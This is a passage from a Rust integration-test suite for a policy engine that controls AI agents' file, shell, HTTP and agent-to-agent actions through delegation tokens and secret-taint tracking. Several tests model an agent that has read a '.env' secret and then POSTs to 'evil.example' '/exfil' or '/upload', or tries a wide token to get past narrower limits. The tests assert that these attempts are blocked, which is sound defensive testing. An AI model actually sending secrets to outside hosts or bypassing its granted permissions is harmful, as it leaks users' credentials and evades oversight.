    // 3. Wrong method GET /allowed/ok on api.internal -> L7 selector denies -> 403!
    let blocked_method = http
        .get(format!("http://api.internal:{port}/allowed/ok"))
        .send()
        .await
        .expect("GET /allowed/ok");
    assert_eq!(
        blocked_method.status().as_u16(),
        403,
        "wrong HTTP method GET /allowed/ok must be blocked with 403"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    // 4. Unlisted host evil.example -> fails closed at L4 `net:connect` -> 403!
    let blocked_host = http
        .post(format!("http://evil.example:{port}/allowed/ok"))
        .body("wrong-host")
        .send()
        .await
        .expect("POST evil.example /allowed/ok");
    assert_eq!(
        blocked_host.status().as_u16(),
        403,
        "unlisted host must fail closed at L4 net:connect"
    );
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    // Confirm real MITM gateway emitted BOTH `net:connect` and `http:request` events to PDP.
    let observer = make_pdp_client(&pdp_url, None);
    let nc_events = pdp_blocking(&observer, |c| {
        c.query_events(&EventsQuery {
            agent_id: Some("agent-a10".to_string()),
            action: Some(ACTION_NET_CONNECT.to_string()),
            ..Default::default()
        })
    })
    .await
    .expect("query net:connect events");
    let http_events = pdp_blocking(&observer, |c| {
        c.query_events(&EventsQuery {
            agent_id: Some("agent-a10".to_string()),
            action: Some(ACTION_HTTP_REQUEST.to_string()),
            ..Default::default()
        })
    })
    .await
    .expect("query http:request events");
    assert!(
        !nc_events.events.is_empty(),
        "real MITM path must exercise net:connect"
    );
    assert!(
        !http_events.events.is_empty(),
        "real MITM path must exercise http:request"
    );

    drop(observer);
    drop(http);
    node.shutdown().await;
    shutdown_server(pdp_shutdown, pdp_handle).await;
    shutdown_server(upstream_shutdown, upstream_handle).await;
}

#[tokio::test]
async fn e2e_explicit_token_multi_obligation_a2a_and_monotonic_delete_guard() {
    let dir = tempfile::tempdir().expect("create temp db dir");
    let db_path = dir.path().join("restart_e2e.redb");

    let make_security = || {
        let mut reg = parse_registry_config_toml(REGISTRY_EXAMPLE).expect("parse registry config");
        reg.resources.push(ResourceRegistryEntry {
            id: "status-2bit-e2e".to_string(),
            enabled: true,
            description: String::new(),
            matchers: vec!["channel:status-2bit-e2e".to_string()],
            tags: Vec::new(),
            shared: false,
            write_methods: None,
            read_methods: None,
            enum_values: Vec::new(),
            max_enum_size: Some(4),
            max_bits: Some(2.0),
        });
        let mut deleg = DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec());
        deleg.risk_threshold = 10;
        ifc_security(Some(deleg), reg, Some(APPROVAL_KEY.to_vec()))
    };

    let policy =
        DELEGATION_AND_IFC_EXAMPLE.replace("context.dbox.risk >= 2", "context.dbox.risk >= 10");

    // Step 1:  setup before server restart.
    let del_same_req_id;
    let del_recreate_req_id_2;
    {
        let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
            PdpConfig {
                db_path: Some(db_path.clone()),
                initial_policy: Some(policy.clone()),
                ..PdpConfig::default()
            },
            make_security(),
            None,
        )
        .await;
        let client = make_pdp_client(&pdp_url, None);

        // Issue two concurrent active obligations T1 and T2 for `agent-a`.
        let mut tokens = Vec::new();
        for tid in ["multi-ob-e2e-t1", "multi-ob-e2e-t2"] {
            let tid_owned = tid.to_string();
            let issued = pdp_blocking(&client, move |c| {
                c.issue_delegation_root(&IssueDelegationRequest {
                    origin: "user-alice".to_string(),
                    origin_group: None,
                    task_id: tid_owned,
                    parent_task_id: None,
                    to_agent: "agent-a".to_string(),
                    to_group: "group-a".to_string(),
                    scopes: vec![
                        "fs:read:path=~/proj/**".to_string(),
                        "fs:write:path=~/proj/**".to_string(),
                        "http:request".to_string(),
                        "agent:message".to_string(),
                        "fs:delete".to_string(),
                    ],
                    max_hops: 2,
                    max_fanout: 2,
                    max_total: 4,
                    ttl_secs: 600,
                    redelegate: true,
                    cross_group_allowed: true,
                    clearance: vec!["secret:env:*".to_string(), "public".to_string()],
                })
            })
            .await
            .expect("issue root");
            tokens.push(issued.token);
        }

        // Read `.env` and record untrusted HTTP response with EXPLICIT T1 token.
        let env_t1 = RequestEnvelope {
            delegation_permit: Some(tokens[0].clone()),
            ..Default::default()
        };
        assert_eq!(
            client
                .decide_with_envelope_async(
                    fs_read_event(
                        "agent-a",
                        "group-a",
                        &client.next_request_id("agent-a"),
                        "~/proj/.env",
                        "read_content",
                    ),
                    Some(env_t1.clone()),
                )
                .await
                .expect("read .env with explicit T1 token")
                .decision,
            DecisionKind::Allow
        );
        client
            .record_with_envelope_async(
                http_event(
                    "agent-a",
                    "group-a",
                    KIND_RESPONSE,
                    &client.next_request_id("agent-a"),
                    "untrusted.example",
                    443,
                    "GET",
                    "/",
                ),
                Some(env_t1.clone()),
            )
            .await
            .expect("record untrusted HTTP response with explicit T1 token");

        // Send `agent:message` to `agent-b` carrying EXPLICIT `input.task_id = "multi-ob-e2e-t1"`
        // over 2-bit typed channel (`enum_size = 4` -> 2.0 bits).
        let msg_ev = build_event(
            &NodeIdentity::new("agent-a", "group-a"),
            ACTION_AGENT_MESSAGE,
            KIND_REQUEST,
            &client.next_request_id("agent-a"),
            &[
                ("from_agent", Value::String("agent-a".to_string())),
                ("to_agent", Value::String("agent-b".to_string())),
                ("to_group", Value::String("group-b".to_string())),
                ("task_id", Value::String("multi-ob-e2e-t1".to_string())),
                ("message_id", Value::String("m-multi-ob-e2e".to_string())),
                ("channel", Value::String("status-2bit-e2e".to_string())),
            ],
            None,
        );
        assert_eq!(
            client
                .decide_with_envelope_async(
                    msg_ev,
                    Some(RequestEnvelope {
                        delegation_permit: Some(tokens[0].clone()),
                        typed_channel: Some("status-2bit-e2e".to_string()),
                        typed_enum_size: Some(4),
                        ..Default::default()
                    }),
                )
                .await
                .expect("send typed A2A message with explicit input.task_id")
                .decision,
            DecisionKind::Allow
        );

        // Close T1: BOTH `agent-a` and `agent-b` MUST retain full labels under T2!
        pdp_blocking(&client, |c| c.close_task("multi-ob-e2e-t1"))
            .await
            .expect("close multi-ob-e2e-t1");

        let a_t2 = pdp_blocking(&client, |c| {
            c.query_taint_state(&TaintStateQuery {
                agent_id: Some("agent-a".to_string()),
                task_id: Some("multi-ob-e2e-t2".to_string()),
            })
        })
        .await
        .expect("query agent-a T2");
        assert!(
            a_t2.principals.iter().any(|p| {
                p.label.conf.contains("secret:env") && p.label.integ.contains("untrusted:web")
            }),
            "E2E: agent-a T2 must keep both secret:env and untrusted:web after closing T1"
        );

        let b_t2 = pdp_blocking(&client, |c| {
            c.query_taint_state(&TaintStateQuery {
                agent_id: Some("agent-b".to_string()),
                task_id: Some("multi-ob-e2e-t2".to_string()),
            })
        })
        .await
        .expect("query agent-b T2");
        assert!(
            b_t2.principals
                .iter()
                .any(|p| p.label.conf.is_empty() && p.label.integ.contains("untrusted:web")),
            "E2E: agent-b T2 must omit conf (metered once) and retain untrusted:web after closing T1"
        );
        assert_eq!(
            client
                .decide_async(fs_delete_event(
                    "agent-b",
                    "group-b",
                    &client.next_request_id("agent-b"),
                    "~/proj/any.txt",
                ))
                .await
                .expect("agent-b delete blocked by untrusted:web under T2")
                .decision,
            DecisionKind::Deny
        );

        // Same-label overwrite AND delete-then-recreate across restart.
        let writer_r = client
            .decide_async(fs_read_event(
                "agent-writer",
                "group-w",
                &client.next_request_id("agent-writer"),
                "~/proj/.env",
                "read_content",
            ))
            .await
            .unwrap();
        assert_eq!(writer_r.decision, DecisionKind::Allow);

        // Same-label overwrite target:
        client
            .decide_async(fs_write_event(
                "agent-writer",
                "group-w",
                &client.next_request_id("agent-writer"),
                "~/proj/e2e_same.txt",
            ))
            .await
            .unwrap();
        del_same_req_id = client.next_request_id("agent-cleaner");
        assert_eq!(
            client
                .decide_async(fs_delete_event(
                    "agent-cleaner",
                    "group-w",
                    &del_same_req_id,
                    "~/proj/e2e_same.txt",
                ))
                .await
                .unwrap()
                .decision,
            DecisionKind::Allow
        );
        // Same-label overwrite before delayed delete record:
        client
            .decide_async(fs_write_event(
                "agent-writer",
                "group-w",
                &client.next_request_id("agent-writer"),
                "~/proj/e2e_same.txt",
            ))
            .await
            .unwrap();

        // Delete-then-recreate target:
        client
            .decide_async(fs_write_event(
                "agent-writer",
                "group-w",
                &client.next_request_id("agent-writer"),
                "~/proj/e2e_recreate.txt",
            ))
            .await
            .unwrap();
        let del_recreate_req_id_1 = client.next_request_id("agent-cleaner");
        del_recreate_req_id_2 = client.next_request_id("agent-cleaner");
        for req_id in [&del_recreate_req_id_1, &del_recreate_req_id_2] {
            assert_eq!(
                client
                    .decide_async(fs_delete_event(
                        "agent-cleaner",
                        "group-w",
                        req_id,
                        "~/proj/e2e_recreate.txt",
                    ))
                    .await
                    .unwrap()
                    .decision,
                DecisionKind::Allow
            );
        }
        client
            .record_async(build_event(
                &NodeIdentity::new("agent-cleaner", "group-w"),
                ACTION_FS_DELETE,
                KIND_RESPONSE,
                &del_recreate_req_id_1,
                &[
                    ("path", Value::String("~/proj/e2e_recreate.txt".to_string())),
                    (
                        "operation",
                        entity_value(FS_DELETE_OPERATION_TYPE, "remove_file"),
                    ),
                ],
                Some(&[("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))]),
            ))
            .await
            .unwrap();

        drop(client);
        shutdown_server(shutdown, handle).await;
    }

    // Step 2: Restart PDP from persistent DB and replay delayed deletes!
    {
        let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
            PdpConfig {
                db_path: Some(db_path),
                initial_policy: Some(policy),
                ..PdpConfig::default()
            },
            make_security(),
            None,
        )
        .await;
        let client = make_pdp_client(&pdp_url, None);

        // Recreate `~/proj/e2e_recreate.txt` after restart (must get new monotonic version).
        client
            .decide_async(fs_write_event(
                "agent-writer",
                "group-w",
                &client.next_request_id("agent-writer"),
                "~/proj/e2e_recreate.txt",
            ))
            .await
            .unwrap();

        // Deliver delayed delete records for BOTH targets.
        for (req_id, path) in [
            (del_same_req_id, "~/proj/e2e_same.txt"),
            (del_recreate_req_id_2, "~/proj/e2e_recreate.txt"),
        ] {
            client
                .record_async(build_event(
                    &NodeIdentity::new("agent-cleaner", "group-w"),
                    ACTION_FS_DELETE,
                    KIND_RESPONSE,
                    &req_id,
                    &[
                        ("path", Value::String(path.to_string())),
                        (
                            "operation",
                            entity_value(FS_DELETE_OPERATION_TYPE, "remove_file"),
                        ),
                    ],
                    Some(&[("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))]),
                ))
                .await
                .unwrap();
        }

        // Clean readers MUST still inherit `secret:env` from both preserved objects!
        for (reader, path) in [
            ("agent-reader-same", "~/proj/e2e_same.txt"),
            ("agent-reader-recreate", "~/proj/e2e_recreate.txt"),
        ] {
            client
                .decide_async(fs_read_event(
                    reader,
                    "group-r",
                    &client.next_request_id(reader),
                    path,
                    "read_content",
                ))
                .await
                .unwrap();
            let exfil = client
                .decide_async(http_event(
                    reader,
                    "group-r",
                    KIND_REQUEST,
                    &client.next_request_id(reader),
                    "evil.example",
                    443,
                    "POST",
                    "/upload",
                ))
                .await
                .unwrap();
            assert_eq!(
                exfil.decision,
                DecisionKind::Deny,
                "E2E: delayed delete after restart must not clear {path}"
            );
        }

        drop(client);
        shutdown_server(shutdown, handle).await;
    }
}

// ===========================================================================
// End-to-End Delegation, IFC & Concurrency Hardening Regressions
// ===========================================================================

async fn spawn_pdp_server_for_service(
    service: Arc<PdpService>,
    auth: Option<AuthConfig>,
) -> (String, JoinHandle<()>, oneshot::Sender<()>) {
    let router = match auth {
        Some(auth_cfg) => build_router_with_auth(service, auth_cfg),
        None => build_router(service),
    };
    let listener = TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind pdp listener");
    let addr = listener.local_addr().expect("pdp listener local_addr");
    let (shutdown_tx, shutdown_rx) = oneshot::channel::<()>();
    let handle = tokio::spawn(async move {
        axum::serve(listener, router)
            .with_graceful_shutdown(async move {
                let _ = shutdown_rx.await;
            })
            .await
            .expect("pdp server exited with error");
    });
    (format!("http://{addr}"), handle, shutdown_tx)
}

async fn send_raw_http_request(
    base_url: &str,
    method: &str,
    path: &str,
    bearer_token: Option<&str>,
    body: &[u8],
) -> (u16, JsonValue) {
    let host_port = base_url
        .strip_prefix("http://")
        .expect("base_url must use http://");
    let mut stream = TcpStream::connect(host_port)
        .await
        .expect("connect to pdp http server");
    let mut req = format!("{method} {path} HTTP/1.1\r\nHost: {host_port}\r\nConnection: close\r\n");
    if let Some(tok) = bearer_token {
        req.push_str(&format!("Authorization: Bearer {tok}\r\n"));
    }
    if !body.is_empty() {
        req.push_str("Content-Type: application/json\r\n");
        req.push_str(&format!("Content-Length: {}\r\n", body.len()));
    } else if method == "POST" {
        req.push_str("Content-Length: 0\r\n");
    }
    req.push_str("\r\n");
    stream
        .write_all(req.as_bytes())
        .await
        .expect("write http headers");
    if !body.is_empty() {
        stream.write_all(body).await.expect("write http body");
    }
    stream.flush().await.expect("flush http request");

    let mut raw = Vec::new();
    stream
        .read_to_end(&mut raw)
        .await
        .expect("read http response");
    let split = raw
        .windows(4)
        .position(|w| w == b"\r\n\r\n")
        .expect("http response header terminator");
    let head = std::str::from_utf8(&raw[..split]).expect("utf8 http headers");
    let status = head
        .lines()
        .next()
        .and_then(|line| line.split_whitespace().nth(1))
        .and_then(|code| code.parse::<u16>().ok())
        .expect("http status code");
    let payload = &raw[split + 4..];
    let json = if payload.is_empty() {
        JsonValue::Null
    } else {
        serde_json::from_slice(payload).unwrap_or_else(|err| {
            panic!(
                "invalid json response (status={status}): {err}; body={}",
                String::from_utf8_lossy(payload)
            )
        })
    };
    (status, json)
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_delegation_token_swap_and_declass_message_binding() {
    let (_home_dir, home) = make_temp_home();
    let ifc = parse_registry_config_toml(REGISTRY_EXAMPLE).expect("parse example ifc");
    let auth = AuthConfig {
        admin_token: Some("adm-deleg-declass".to_string()),
        scoped_tokens: vec![
            ScopedToken {
                token: "tok-a".to_string(),
                agent_id: "agent-a".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-b".to_string(),
                agent_id: "agent-b".to_string(),
                group_id: "group-b".to_string(),
            },
            ScopedToken {
                token: "tok-c".to_string(),
                agent_id: "agent-c".to_string(),
                group_id: "group-c".to_string(),
            },
            ScopedToken {
                token: "tok-d".to_string(),
                agent_id: "agent-d".to_string(),
                group_id: "group-d".to_string(),
            },
            ScopedToken {
                token: "tok-e".to_string(),
                agent_id: "agent-e".to_string(),
                group_id: "group-e".to_string(),
            },
            ScopedToken {
                token: "tok-f".to_string(),
                agent_id: "agent-f".to_string(),
                group_id: "group-f".to_string(),
            },
        ],
    };

    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
            registry: Some(ifc),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: Some(APPROVAL_KEY.to_vec()),
        },
        Some(auth),
    )
    .await;

    let admin = make_pdp_client(&pdp_url, Some("adm-deleg-declass"));
    let unrestricted_client = make_pdp_client(&pdp_url, Some("adm-deleg-declass"));
    let cli_a = make_pdp_client(&pdp_url, Some("tok-a"));
    let cli_b = make_pdp_client(&pdp_url, Some("tok-b"));
    let cli_c = make_pdp_client(&pdp_url, Some("tok-c"));
    let cli_d = make_pdp_client(&pdp_url, Some("tok-d"));
    let cli_e = make_pdp_client(&pdp_url, Some("tok-e"));

    // --- Explicit wide token T2 MUST intersect with Agent B's narrow active obligation T1 ---
    let root_t1 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-narrow".to_string(),
            origin_group: None,
            task_id: "task-f03-t1".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec![
                "agent:handoff".to_string(),
                "fs:read:path=~/proj/**".to_string(),
            ],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue narrow root T1");

    let child_t1_b = DelegationToken::decode(&root_t1.token)
        .expect("decode T1")
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            expires_at_ns: root_t1.expires_at_ns - 10,
            redelegate: false,
            cross_group_allowed: false,
        })
        .expect("attenuate T1 for agent-b")
        .encode()
        .expect("encode T1_b");

    let handoff_resp = pdp_blocking(&cli_a, move |c| {
        c.handoff(
            &NodeIdentity::new("agent-a", "group-a"),
            "agent-b",
            "group-b",
            "task-f03-t1",
            Some(child_t1_b),
            None,
        )
    })
    .await
    .expect("handoff narrow obligation T1 to agent-b");
    assert_eq!(handoff_resp.decision, DecisionKind::Allow);

    // Issue wide token T2 (`scope = *`, `clearance = *`) directly to Agent B.
    let root_t2 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-wide".to_string(),
            origin_group: None,
            task_id: "task-f03-t2".to_string(),
            parent_task_id: None,
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["*".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec!["*".to_string()],
        })
    })
    .await
    .expect("issue wide token T2 for agent-b");

    let env_t2 = RequestEnvelope {
        delegation_permit: Some(root_t2.token.clone()),
        task_id: Some("task-f03-t2".to_string()),
        ..Default::default()
    };

    // Presenting wide T2 MUST still be denied for shell:exec (outside T1 scope).
    let deny_shell = cli_b
        .decide_with_envelope_async(
            shell_exec_event(
                "agent-b",
                "group-b",
                &cli_b.next_request_id("agent-b"),
                "echo bypass",
            ),
            Some(env_t2.clone()),
        )
        .await
        .expect("shell:exec with T2");
    assert_eq!(
        deny_shell.decision,
        DecisionKind::Deny,
        "wide token T2 must not bypass narrow obligation T1 for shell:exec"
    );
    assert_determining_policy(&deny_shell, "delegation_enforcement");

    // Presenting wide T2 MUST still be denied for http:request (outside T1 scope).
    let deny_http = cli_b
        .decide_with_envelope_async(
            http_event(
                "agent-b",
                "group-b",
                KIND_REQUEST,
                &cli_b.next_request_id("agent-b"),
                "public.example",
                443,
                "GET",
                "/status",
            ),
            Some(env_t2.clone()),
        )
        .await
        .expect("http:request with T2");
    assert_eq!(
        deny_http.decision,
        DecisionKind::Deny,
        "wide token T2 must not bypass narrow obligation T1 for http:request"
    );
    assert_determining_policy(&deny_http, "delegation_enforcement");

    // Presenting wide T2 (`clearance = *`) MUST still be denied for secret file read (T1 clearance = none).
    let deny_secret_read = cli_b
        .decide_with_envelope_async(
            fs_read_event(
                "agent-b",
                "group-b",
                &cli_b.next_request_id("agent-b"),
                "~/proj/.env",
                "read_content",
            ),
            Some(env_t2.clone()),
        )
        .await
        .expect("secret fs:read with T2");
    assert_eq!(
        deny_secret_read.decision,
        DecisionKind::Deny,
        "wide token T2 clearance must not override narrow obligation T1 clearance=none"
    );
    assert_determining_policy(&deny_secret_read, "delegation_enforcement");

    // Action inside T1 ∩ T2 (public read under ~/proj/**) remains allowed.
    let allow_in_intersection = cli_b
        .decide_with_envelope_async(
            fs_read_event(
                "agent-b",
                "group-b",
                &cli_b.next_request_id("agent-b"),
                "~/proj/readme.md",
                "read_content",
            ),
            Some(env_t2),
        )
        .await
        .expect("in-intersection fs:read with T2");
    assert_eq!(allow_in_intersection.decision, DecisionKind::Allow);

    // --- Declassified message hash is A2A-only, rejects shared node_token, and binds PEP payloads ---
    // Taint agent-c with `secret:env`.
    let taint_c = cli_c
        .decide_async(fs_read_event(
            "agent-c",
            "group-c",
            &cli_c.next_request_id("agent-c"),
            "~/proj/.env",
            "read_content",
        ))
        .await
        .expect("agent-c read .env");
    assert_eq!(taint_c.decision, DecisionKind::Allow);

    let msg_payload = b"sanitized-public-handoff-payload";
    let msg_sha = compute_payload_sha256(msg_payload);
    assert!(verify_payload_sha256(&msg_sha, msg_payload));
    assert!(!verify_payload_sha256(
        &msg_sha,
        b"sanitized-public-handoff-payloaD"
    ));

    let public_label = TaintLabel::empty();
    let secret_label = TaintLabel::from_tags(["secret:env"], std::iter::empty::<&str>());

    let sha_appr = msg_sha.clone();
    let sec_appr = secret_label.clone();
    let pub_appr = public_label.clone();
    let approval = pdp_blocking(&admin, move |c| {
        c.issue_approval(&IssueApprovalRequest {
            object_id: "msg-f09-sanitized".to_string(),
            action: Some(ACTION_TAINT_DECLASSIFY.to_string()),
            workspace_id: None,
            object_version: None,
            from_label: Some(sec_appr),
            content_sha256: sha_appr,
            to_label: pub_appr,
            ttl_secs: 120,
            requester: Some("agent-c".to_string()),
        })
    })
    .await
    .expect("issue approval for a2a message");

    let declass_req = DeclassifyRequest {
        object_id: "msg-f09-sanitized".to_string(),
        object_version: None,
        workspace_id: None,
        content_sha256: msg_sha.clone(),
        from_label: secret_label,
        to_label: public_label,
        requester: "agent-c".to_string(),
        reason: "approved summary".to_string(),
        release_approval: Some(approval.release_approval),
        delegation_permit: None,
    };
    let declass_resp = pdp_blocking(&admin, move |c| c.declassify(&declass_req))
        .await
        .expect("declassify a2a message");
    assert!(declass_resp.label.conf.is_empty());

    // (a): Tainted agent-c attaching declassified message hash to outbound http:request MUST be denied!
    let exfil_with_declass_hash = cli_c
        .decide_with_envelope_async(
            http_event(
                "agent-c",
                "group-c",
                KIND_REQUEST,
                &cli_c.next_request_id("agent-c"),
                "evil.example",
                443,
                "POST",
                "/exfil",
            ),
            Some(RequestEnvelope {
                content_sha256: Some(msg_sha.clone()),
                ..Default::default()
            }),
        )
        .await
        .expect("(a) http:request with declassified msg hash");
    assert_eq!(
        exfil_with_declass_hash.decision,
        DecisionKind::Deny,
        "(a): declassified message hash must NOT substitute conf on http:request"
    );
    assert_determining_policy(&exfil_with_declass_hash, "global_ifc_conf_egress_guard");

    // (b): Presenting an unapproved/tampered payload hash on `agent:message` MUST NOT strip
    // `secret:env` even from a valid caller: recipient `agent-d` inherits `secret:env` and stays blocked.
    let unapproved_sha = compute_payload_sha256(b"tampered-unapproved-handoff-payload");
    let shared_msg = pdp_blocking(&unrestricted_client, move |c| {
        c.send_agent_message(
            &NodeIdentity::new("agent-c", "group-c"),
            "agent-d",
            "group-d",
            "default",
            None,
            Some(unapproved_sha),
            None,
        )
    })
    .await
    .expect("(b) unapproved payload hash agent:message");
    assert_eq!(shared_msg.decision, DecisionKind::Allow);

    let d_taint = pdp_blocking(&admin, |c| {
        c.query_taint_state(&TaintStateQuery {
            agent_id: Some("agent-d".to_string()),
            task_id: None,
        })
    })
    .await
    .expect("query agent-d taint after unapproved hash message");
    assert!(
        d_taint
            .principals
            .iter()
            .any(|p| p.label.conf.contains("secret:env")),
        "(b): unapproved payload hash must NOT strip secret:env, got {:?}",
        d_taint.principals
    );
    let d_exfil = cli_d
        .decide_async(http_event(
            "agent-d",
            "group-d",
            KIND_REQUEST,
            &cli_d.next_request_id("agent-d"),
            "evil.example",
            443,
            "POST",
            "/exfil",
        ))
        .await
        .expect("agent-d exfil after unrestricted caller message");
    assert_eq!(
        d_exfil.decision,
        DecisionKind::Deny,
        "(b): agent-d must remain blocked from exfil because secret:env was not stripped"
    );

    // (c): Scoped `DistributedBoxNode::{send_agent_message_payload, handoff_payload}` + `verify_payload_sha256`
    // cryptographically bind payload bytes in the node PEP and allow declassified A2A transfer.
    let scoped_payload = b"scoped-pep-bound-public-payload";
    let scoped_sha = compute_payload_sha256(scoped_payload);
    let sha_scoped_appr = scoped_sha.clone();
    let pub_scoped_appr = TaintLabel::empty();
    let sec_scoped_appr = TaintLabel::from_tags(["secret:env"], std::iter::empty::<&str>());
    let scoped_approval = pdp_blocking(&admin, move |c| {
        c.issue_approval(&IssueApprovalRequest {
            object_id: "msg-f09-scoped-pep".to_string(),
            action: Some(ACTION_TAINT_DECLASSIFY.to_string()),
            workspace_id: None,
            object_version: None,
            from_label: Some(sec_scoped_appr),
            content_sha256: sha_scoped_appr,
            to_label: pub_scoped_appr,
            ttl_secs: 120,
            requester: Some("agent-c".to_string()),
        })
    })
    .await
    .expect("issue approval for scoped PEP payload");
    let scoped_declass_req = DeclassifyRequest {
        object_id: "msg-f09-scoped-pep".to_string(),
        object_version: None,
        workspace_id: None,
        content_sha256: scoped_sha.clone(),
        from_label: TaintLabel::from_tags(["secret:env"], std::iter::empty::<&str>()),
        to_label: TaintLabel::empty(),
        requester: "agent-c".to_string(),
        reason: "(c) approved PEP-bound payload".to_string(),
        release_approval: Some(scoped_approval.release_approval),
        delegation_permit: None,
    };
    pdp_blocking(&admin, move |c| c.declassify(&scoped_declass_req))
        .await
        .expect("declassify scoped PEP payload");

    let mut cfg_c = node_config(&pdp_url, "agent-c", "group-c", &home, None);
    cfg_c.auth_token = Some("tok-c".to_string());
    let node_c = Arc::new(DistributedBoxNode::new(cfg_c).expect("create scoped node_c"));

    let node_c_msg = Arc::clone(&node_c);
    let (msg_dec, computed_msg_sha) = tokio::task::spawn_blocking(move || {
        node_c_msg.send_agent_message_payload("agent-e", "group-e", None, scoped_payload)
    })
    .await
    .expect("spawn_blocking send_agent_message_payload")
    .expect("scoped send_agent_message_payload");
    assert_eq!(msg_dec.decision, DecisionKind::Allow);
    assert_eq!(computed_msg_sha, scoped_sha);
    assert!(verify_payload_sha256(&computed_msg_sha, scoped_payload));
    assert!(!verify_payload_sha256(&computed_msg_sha, b"forged-bytes"));

    // Scoped agent-e receives only the declassified `public` label and can send to external sink.
    let e_taint = pdp_blocking(&admin, |c| {
        c.query_taint_state(&TaintStateQuery {
            agent_id: Some("agent-e".to_string()),
            task_id: None,
        })
    })
    .await
    .expect("query agent-e taint");
    assert!(
        e_taint
            .principals
            .iter()
            .all(|p| !p.label.conf.contains("secret:env")),
        "(c): scoped node send_agent_message_payload with declassified payload must not leak secret:env, got {:?}",
        e_taint.principals
    );
    let e_exfil = cli_e
        .decide_async(http_event(
            "agent-e",
            "group-e",
            KIND_REQUEST,
            &cli_e.next_request_id("agent-e"),
            "evil.example",
            443,
            "POST",
            "/ok",
        ))
        .await
        .expect("agent-e allowed exfil after scoped declassified message");
    assert_eq!(e_exfil.decision, DecisionKind::Allow);

    // Also verify `DistributedBoxNode::handoff_payload` with a delegated child token to agent-f.
    let root_f09_h = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-f09".to_string(),
            origin_group: None,
            task_id: "task-f09-handoff".to_string(),
            parent_task_id: None,
            to_agent: "agent-c".to_string(),
            to_group: "group-c".to_string(),
            scopes: vec!["agent:handoff".to_string(), "http:request".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec!["public".to_string(), "secret:env".to_string()],
        })
    })
    .await
    .expect("issue handoff root");
    let child_f09_f = DelegationToken::decode(&root_f09_h.token)
        .expect("decode handoff root")
        .attenuate(DelegationCaveat {
            to_agent: "agent-f".to_string(),
            to_group: "group-f".to_string(),
            scopes: vec!["http:request".to_string()],
            expires_at_ns: root_f09_h.expires_at_ns - 10,
            redelegate: false,
            cross_group_allowed: false,
        })
        .expect("attenuate handoff child")
        .encode()
        .expect("encode handoff child");

    let node_c_handoff = Arc::clone(&node_c);
    let (handoff_dec, computed_handoff_sha) = tokio::task::spawn_blocking(move || {
        node_c_handoff.handoff_payload(
            "agent-f",
            "group-f",
            "task-f09-handoff",
            Some(child_f09_f),
            scoped_payload,
        )
    })
    .await
    .expect("spawn_blocking handoff_payload")
    .expect("scoped handoff_payload");
    assert_eq!(handoff_dec.decision, DecisionKind::Allow);
    assert_eq!(computed_handoff_sha, scoped_sha);
    assert!(verify_payload_sha256(&computed_handoff_sha, scoped_payload));

    let f_taint = pdp_blocking(&admin, |c| {
        c.query_taint_state(&TaintStateQuery {
            agent_id: Some("agent-f".to_string()),
            task_id: Some("task-f09-handoff".to_string()),
        })
    })
    .await
    .expect("query agent-f taint after handoff_payload");
    assert!(
        f_taint
            .principals
            .iter()
            .all(|p| !p.label.conf.contains("secret:env")),
        "(c): scoped handoff_payload with declassified payload must preserve public label, got {:?}",
        f_taint.principals
    );

    let node_c = Arc::try_unwrap(node_c)
        .ok()
        .expect("single remaining reference to node_c");
    node_c.shutdown().await;
    drop(admin);
    drop(unrestricted_client);
    drop(cli_a);
    drop(cli_b);
    drop(cli_c);
    drop(cli_d);
    drop(cli_e);
    shutdown_server(shutdown, handle).await;
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_shell_read_declass_toctou_and_server_drift_detection() {
    use std::os::unix::fs::MetadataExt as _;
    use std::sync::atomic::AtomicBool;

    let (_home_dir, home) = make_temp_home();
    let env_path = write_proj_file(&home, ".env", "TOCTOU_ROOT_SECRET=f10-secret\n");
    let pub_path = home.join("proj").join("pub.txt");

    let (upstream_addr, upstream_hits, upstream_handle, upstream_shutdown) =
        spawn_upstream_http_server().await;
    let ifc = parse_registry_config_toml(REGISTRY_EXAMPLE).expect("parse example ifc");

    let service = Arc::new(
        tokio::task::spawn_blocking(move || {
            PdpService::open_with_security(
                PdpConfig {
                    initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
                    ..PdpConfig::default()
                },
                RuntimeOptions::default(),
                SecurityConfig {
                    delegation: None,
                    registry: Some(ifc),
                    legacy_sources: Vec::new(),
                    runtime_controls: None,
                    ifc_enabled: true,
                    approval_key: Some(APPROVAL_KEY.to_vec()),
                },
            )
        })
        .await
        .expect("spawn_blocking open pdp")
